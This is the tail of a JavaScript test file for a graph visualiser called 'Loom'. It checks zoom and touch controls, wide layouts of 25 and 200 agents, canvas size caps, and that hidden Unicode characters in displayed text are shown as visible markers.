  // Both cross-agent edges (knot 10 at Y < 0 and knot 12 at 0 <= Y < band) must clamp into band 0 (1 bundle, not 2, and no bundle with y < 0).
  assert.strictEqual(
    tallBeziers.length,
    1,
    `expected negative-Y edge to clamp into band 0 (1 bundle total), got ${tallBeziers.length}: ${JSON.stringify(tallBeziers)}`
  );

  // 11. Zoom controls (+/-/Reset), touch double-tap + pinch zoom, and .side close button.
  const zIn = byId.get("zoom-in"), zOut = byId.get("zoom-out"), zReset = byId.get("zoom-reset");
  assert.strictEqual(zOut.disabled, true, "zoom-out should start disabled when unzoomed");
  assert.strictEqual(zReset.disabled, true, "zoom-reset should start disabled when unzoomed");
  assert.strictEqual(zIn.disabled, false, "zoom-in should be enabled once loaded");
  zIn.dispatch("click", {});
  assert.strictEqual(zOut.disabled, false, "clicking zoom-in should enable zoom-out");
  assert.strictEqual(zReset.disabled, false, "clicking zoom-in should enable zoom-reset");
  zReset.dispatch("click", {});
  assert.strictEqual(zOut.disabled, true, "clicking zoom-reset should disable zoom-out");
  assert.strictEqual(zReset.disabled, true, "clicking zoom-reset should disable zoom-reset");

  // Touch double-tap zooms in, and a second double-tap resets zoom.
  advanceTime(500);
  win.dispatch("pointerdown", { pointerType: "touch", pointerId: 1, clientX: 200, clientY: 300 });
  win.dispatch("pointerup", { pointerType: "touch", pointerId: 1, clientX: 200, clientY: 300 });
  advanceTime(120);
  win.dispatch("pointerdown", { pointerType: "touch", pointerId: 2, clientX: 204, clientY: 302 });
  win.dispatch("pointerup", { pointerType: "touch", pointerId: 2, clientX: 204, clientY: 302 });
  assert.strictEqual(zReset.disabled, false, "touch double-tap should zoom in");
  advanceTime(500);
  win.dispatch("pointerdown", { pointerType: "touch", pointerId: 3, clientX: 200, clientY: 300 });
  win.dispatch("pointerup", { pointerType: "touch", pointerId: 3, clientX: 200, clientY: 300 });
  advanceTime(120);
  win.dispatch("pointerdown", { pointerType: "touch", pointerId: 4, clientX: 202, clientY: 301 });
  win.dispatch("pointerup", { pointerType: "touch", pointerId: 4, clientX: 202, clientY: 301 });
  assert.strictEqual(zReset.disabled, true, "second touch double-tap should reset zoom");

  // Touch two-finger pinch out zooms in.
  advanceTime(500);
  win.dispatch("pointerdown", { pointerType: "touch", pointerId: 10, clientX: 200, clientY: 260 });
  win.dispatch("pointerdown", { pointerType: "touch", pointerId: 11, clientX: 200, clientY: 340 });
  win.dispatch("pointermove", { pointerType: "touch", pointerId: 11, clientX: 200, clientY: 460 });
  win.dispatch("pointerup", { pointerType: "touch", pointerId: 10, clientX: 200, clientY: 260 });
  win.dispatch("pointerup", { pointerType: "touch", pointerId: 11, clientX: 200, clientY: 460 });
  assert.strictEqual(zReset.disabled, false, "touch pinch-out should zoom in");
  zReset.dispatch("click", {});

  // Selecting a knot renders .side-close and clicking it closes/deselects cleanly.
  const closeBtn = side.querySelector(".side-close");
  assert(closeBtn, "selected knot specimen card must render .side-close button");
  closeBtn.dispatch("click", {});
  assert(side.textContent.includes("Hover a knot"), "clicking .side-close must deselect and show hint");
  assert(!hasAncestryVeil(), "clicking .side-close must clear pinned ancestry");

  // 12. Adaptive agent band: right margin reclaimed when labels suppressed, horizontal scroll for >12 agents,
  // non-overlapping --col widths, ringed repeat headers, and dashed roots for agents >= 12.
  // 12a. Dense fixture (2 agents, 1000px window, labels suppressed): rightmost agent reclaims the 160px margin (> 900px).
  const denseAgents = byId.get("agents").children;
  const denseRightX = parseFloat(denseAgents[1].style.left);
  assert(denseRightX > 900, `expected dense right margin to be reclaimed (colX[1] > 900), got ${denseRightX}`);

  // 12b. 25-agent fixture in a 1000px window: expands --loom-w for horizontal scroll (>= 1500px),
  // keeps column spacing >= 60px with --col <= spacing, marks agents >= 12 with class 'repeat',
  // and draws dashed roots (setLineDash [6, 4]) for agents >= 12.
  const t25 = 1793000000000;
  const ids25 = [], kind25 = [], author25 = [], parents25 = [], time25 = [], depth25 = [], tags25 = [];
  for (let i = 0; i < 50; i++) {
    ids25.push(hexId(20000 + i));
    kind25.push("claim");
    author25.push(i % 25);
    parents25.push(i >= 25 ? [i - 25] : []);
    time25.push(t25 + i * 10000);
    depth25.push(i);
    tags25.push([]);
  }
  const agents25 = Array.from({ length: 25 }, (_, a) => ({
    agent: hexId(30000 + a),
    name: `agent-${a}`,
    contributions: 2,
    first_ms: t25,
    last_ms: t25 + 500000,
  }));
  const fix25 = {
    route(url) {
      if (url === "/api/ground") return { ground: hexId(88888), name: "25-agents", now_ms: t25 + 600000, contributions: 50, heads: [ids25[49]], cursor: ids25[49], policy: { min_passes: 1, validators: [] }, agents: agents25 };
      if (url === "/api/graph") return { cursor: ids25[49], more: false, ids: ids25, kind: kind25, author: author25, parents: parents25, time: time25, depth: depth25, tags: tags25, refs: [], retracted: [], failed: [], retracts: [] };
      if (url === "/api/status") return { policy: { min_passes: 1, validators: [] }, statuses: {}, conflicts: [] };
      if (url.startsWith("/api/contributions")) {
        return {
          contributions: ids25.map((id, i) => ({ id, kind: "claim", author: agents25[i % 25].agent, author_name: agents25[i % 25].name, body: { statement: `c${i}`, tags: [] } })),
          cursor: ids25[49],
          more: false,
        };
      }
      return undefined;
    },
  };
  const run25 = await runLoom(fix25);
  const loomW25 = parseFloat(run25.byId.get("window").style["--loom-w"]);
  assert(loomW25 >= 1500, `expected 25 agents to widen --loom-w for horizontal scroll (>=1500), got ${loomW25}`);
  const els25 = run25.byId.get("agents").children;
  assert.strictEqual(els25.length, 25, "expected 25 agent headers");
  const spacing25 = parseFloat(els25[1].style.left) - parseFloat(els25[0].style.left);
  assert(spacing25 >= 60, `expected readable >=60px column spacing for 25 agents, got ${spacing25}`);
  for (let a = 0; a < 25; a++) {
    const colW = parseFloat(els25[a].style["--col"]);
    assert(colW <= spacing25, `agent ${a} --col (${colW}) must not exceed column spacing (${spacing25})`);
    assert.strictEqual(els25[a].className.includes("repeat"), a >= 12, `agent ${a} repeat class mismatch: ${els25[a].className}`);
  }
  const dashes25 = run25.loomCanvas._ops.filter((o) => o.op === "setLineDash" && o.dash.length > 0);
  assert(dashes25.length >= 13, `expected dashed root strokes for agents 12..24 (>=13 calls), got ${dashes25.length}`);

  // 13. Follow-ups: B.shown + U+2028/U+2029 across Loom untrusted text, suppressClick expiry + zoomBy guard,
  // and canvas backing-store area cap (<= 16M device px) + compact header thinning when capped.
  // 13a. B.shown on ground name, agent headings, knot labels, hover tooltip, detail card, and lineage (incl. U+2028/U+2029).
  const tSafe = 1793000000000;
  const idsSafe = [hexId(40001), hexId(40002)];
  const agentSafeKey = hexId(40100);
  const fixSafe = {
    route(url) {
      if (url === "/api/ground") {
        return {
          ground: hexId(40999),
          name: "ground\u2028name\u202e",
          now_ms: tSafe + 30000,
          contributions: 2,
          heads: [idsSafe[1]],
          cursor: idsSafe[1],
          policy: { min_passes: 1, validators: [] },
          agents: [{ agent: agentSafeKey, name: "ag\u2029ent\u200b", contributions: 2, first_ms: tSafe, last_ms: tSafe + 10000 }],
        };
      }
      if (url === "/api/graph") {
        return {
          cursor: idsSafe[1],
          more: false,
          ids: idsSafe,
          kind: ["claim", "artifact"],
          author: [0, 0],
          parents: [[], [0]],
          time: [tSafe, tSafe + 10000],
          depth: [0, 1],
          tags: [["tag\u2028a"], []],
          refs: [],
          retracted: [],
          failed: [],
          retracts: [],
        };
      }
      if (url === "/api/status") return { policy: { min_passes: 1, validators: [] }, statuses: {}, conflicts: [] };
      const c0 = {
        id: idsSafe[0],
        kind: "claim",
        author: agentSafeKey,
        author_name: "ag\u2029ent\u200b",
        parents: [],
        timestamp_ms: tSafe,
        retracted: false,
        body: { statement: "parent\u2028line\u2029stmt\u200b", tags: ["tag\u2028a"] },
        assessment: { id: idsSafe[0], status: "pending", passes: [], fails: [], superseded_by: [] },
        referrers: [],
        intents: [],
      };
      const c1 = {
        id: idsSafe[1],
        kind: "artifact",
        author: agentSafeKey,
        author_name: "ag\u2029ent\u200b",
        parents: [idsSafe[0]],
        timestamp_ms: tSafe + 10000,
        retracted: false,
        body: { name: "art\u2028\u2029\u202e.md", media_type: "text/\u200bplain", size: 12, text: "a\u2028b\u2029c" },
        assessment: { id: idsSafe[1], status: "pending", passes: [], fails: [], superseded_by: [] },
        referrers: [],
        intents: [],
      };
      if (url.startsWith("/api/contributions")) return { contributions: [c0, c1], cursor: idsSafe[1], more: false };
      if (url === `/api/contribution/${idsSafe[0]}`) return c0;
      if (url === `/api/contribution/${idsSafe[1]}`) return c1;
      return undefined;
    },
  };
  const safeRun = await runLoom(fixSafe, `#${idsSafe[1]}`);
  const hasRawHidden = (s) => /[\u200b\u2028\u2029\u202e]/.test(s);
  const marksIn = (el) => el.querySelectorAll(".invisible").map((n) => n.textContent);
  const gName = safeRun.byId.get("ground-name");
  assert(marksIn(gName).includes("U+2028") && marksIn(gName).includes("U+202E") && !hasRawHidden(gName.textContent), `ground-name must mark U+2028/U+202E: ${JSON.stringify(marksIn(gName))}`);
  const agHeading = safeRun.byId.get("agents").querySelector(".heading");
  assert(marksIn(agHeading).includes("U+2029") && marksIn(agHeading).includes("U+200B") && !hasRawHidden(agHeading.textContent), `agent heading must mark U+2029/U+200B: ${JSON.stringify(marksIn(agHeading))}`);
  const knotLbls = safeRun.byId.get("labels").querySelectorAll(".knot-label");
  assert(knotLbls.length >= 2, `expected stitched knot labels, got ${knotLbls.length}`);
  const knotMarks = knotLbls.flatMap((el) => marksIn(el));
  assert(knotMarks.includes("U+2028") && knotMarks.includes("U+2029") && knotMarks.includes("U+202E"), `knot labels must mark U+2028/U+2029/U+202E: ${JSON.stringify(knotMarks)}`);
  assert(!hasRawHidden(safeRun.byId.get("labels").textContent), "raw hidden characters must not reach stitched knot labels");
  const safeSide = safeRun.byId.get("side");
  const sideMarks = marksIn(safeSide);
  assert(sideMarks.includes("U+2028") && sideMarks.includes("U+2029") && sideMarks.includes("U+202E") && sideMarks.includes("U+200B"), `side panel/lineage must mark hidden chars: ${JSON.stringify(sideMarks)}`);
  assert(!hasRawHidden(safeSide.textContent), "raw hidden characters must not reach Loom side panel or lineage");
  // Hover over the artifact knot to check tooltip marks too.
  const safeArtDraw = safeRun.loomCanvas._ops.find((o) => o.op === "strokePath" && o.d === safeRun.Bracken.SHAPES.artifact);
  assert(safeArtDraw, "expected artifact draw in safeRun");
  safeRun.byId.get("window").dispatch("pointermove", { clientX: safeArtDraw.x, clientY: safeArtDraw.y });
  for (let k = 0; k < 10; k++) await new Promise((r) => setImmediate(r));
  const hoverEl = safeRun.byId.get("hover-label");
  assert(marksIn(hoverEl).includes("U+2028") && marksIn(hoverEl).includes("U+2029") && !hasRawHidden(hoverEl.textContent), `hover tooltip must mark U+2028/U+2029: ${JSON.stringify(marksIn(hoverEl))}`);

  // 13b. suppressClick expires when no synthetic click follows a touch pinch, and zoomBy ignores non-finite inputs.
  win.dispatch("wheel", { ctrlKey: true, clientY: NaN, deltaY: NaN, preventDefault() {} });
  assert.strictEqual(zReset.disabled, true, "non-finite wheel zoom input must be ignored cleanly");
  advanceTime(500);
  win.dispatch("pointerdown", { pointerType: "touch", pointerId: 20, clientX: 200, clientY: 260 });
  win.dispatch("pointerdown", { pointerType: "touch", pointerId: 21, clientX: 200, clientY: 340 });
  win.dispatch("pointermove", { pointerType: "touch", pointerId: 21, clientX: 200, clientY: 420 });
  win.dispatch("pointerup", { pointerType: "touch", pointerId: 20, clientX: 200, clientY: 260 });
  win.dispatch("pointerup", { pointerType: "touch", pointerId: 21, clientX: 200, clientY: 420 });
  zReset.dispatch("click", {});
  // No click fires right after pinch; advance past the 400ms suppression window, then click the artifact.
  advanceTime(500);
  win.dispatch("pointermove", { clientX: pendingDraw.x, clientY: pendingDraw.y });
  win.dispatch("click", {});
  for (let k = 0; k < 15; k++) await new Promise((r) => setImmediate(r));
  assert(side.textContent.includes("docs/pending.md"), `next click after pinch expiry must not be swallowed, got: ${side.textContent}`);

  // 13c. Canvas backing-store area cap (<= 16M device px at dpr=3, H=900) and non-overlapping compact agent headers.
  const nAgentsCap = 200;
  const idsCap = [], kindCap = [], authorCap = [], parentsCap = [], timeCap = [], depthCap = [], tagsCap = [];
  for (let i = 0; i < nAgentsCap; i++) {
    idsCap.push(hexId(50000 + i));
    kindCap.push("claim");
    authorCap.push(i);
    parentsCap.push([]);
    timeCap.push(t25 + i * 1000);
    depthCap.push(0);
    tagsCap.push([]);
  }
  const agentsCap = Array.from({ length: nAgentsCap }, (_, a) => ({
    agent: hexId(60000 + a),
    name: `ag-${a}`,
    contributions: 1,
    first_ms: t25,
    last_ms: t25 + 200000,
  }));
  const fixCap = {
    route(url) {
      if (url === "/api/ground") return { ground: hexId(69999), name: "cap-200", now_ms: t25 + 300000, contributions: nAgentsCap, heads: [idsCap[nAgentsCap - 1]], cursor: idsCap[nAgentsCap - 1], policy: { min_passes: 1, validators: [] }, agents: agentsCap };
      if (url === "/api/graph") return { cursor: idsCap[nAgentsCap - 1], more: false, ids: idsCap, kind: kindCap, author: authorCap, parents: parentsCap, time: timeCap, depth: depthCap, tags: tagsCap, refs: [], retracted: [], failed: [], retracts: [] };
      if (url === "/api/status") return { policy: { min_passes: 1, validators: [] }, statuses: {}, conflicts: [] };
      if (url.startsWith("/api/contributions")) {
        return {
          contributions: idsCap.map((id, i) => ({ id, kind: "claim", author: agentsCap[i].agent, author_name: agentsCap[i].name, body: { statement: `s${i}`, tags: [] } })),
          cursor: idsCap[nAgentsCap - 1],
          more: false,
        };
      }
      return undefined;
    },
  };
  const runCap = await runLoom(fixCap, "", 900, 3);
  const pxArea = runCap.loomCanvas.width * runCap.loomCanvas.height;
  assert(
    pxArea <= 16000000,
    `expected backing-store pixel area <= 16,000,000 at dpr=3 H=900 with 200 agents, got ${runCap.loomCanvas.width}x${runCap.loomCanvas.height} = ${pxArea}`
  );
  const capEls = runCap.byId.get("agents").children;
  const visibleHeaders = capEls.filter((el) => !el.className.includes("compact"));
  const compactHeaders = capEls.filter((el) => el.className.includes("compact"));
  assert(compactHeaders.length > 0 && visibleHeaders.length > 1, `expected compact header thinning at 200 capped agents, got ${visibleHeaders.length} visible / ${compactHeaders.length} compact`);
  for (let k = 1; k < visibleHeaders.length; k++) {
    const gap = parseFloat(visibleHeaders[k].style.left) - parseFloat(visibleHeaders[k - 1].style.left);
    const colW = parseFloat(visibleHeaders[k - 1].style["--col"]);
    assert(gap >= colW - 0.5, `visible headers ${k - 1} and ${k} overlap: gap ${gap} < --col ${colW}`);
  }

  console.log("OK: dense artifact draw, bucketed >400 draw, z-order, hit preference, detail panel, legend filter, artifact jump, safe text preview, pinned ancestry, clickable lineage, hashchange, dense ancestry threshold + note, negative-Y band clamp, zoom controls + finite guard, touch zoom + click expiry, side close, adaptive agent band, B.shown across Loom, and canvas area cap all pass.");
}

main().catch((err) => {
  console.error("FAIL:", err.message);
  process.exit(1);
});
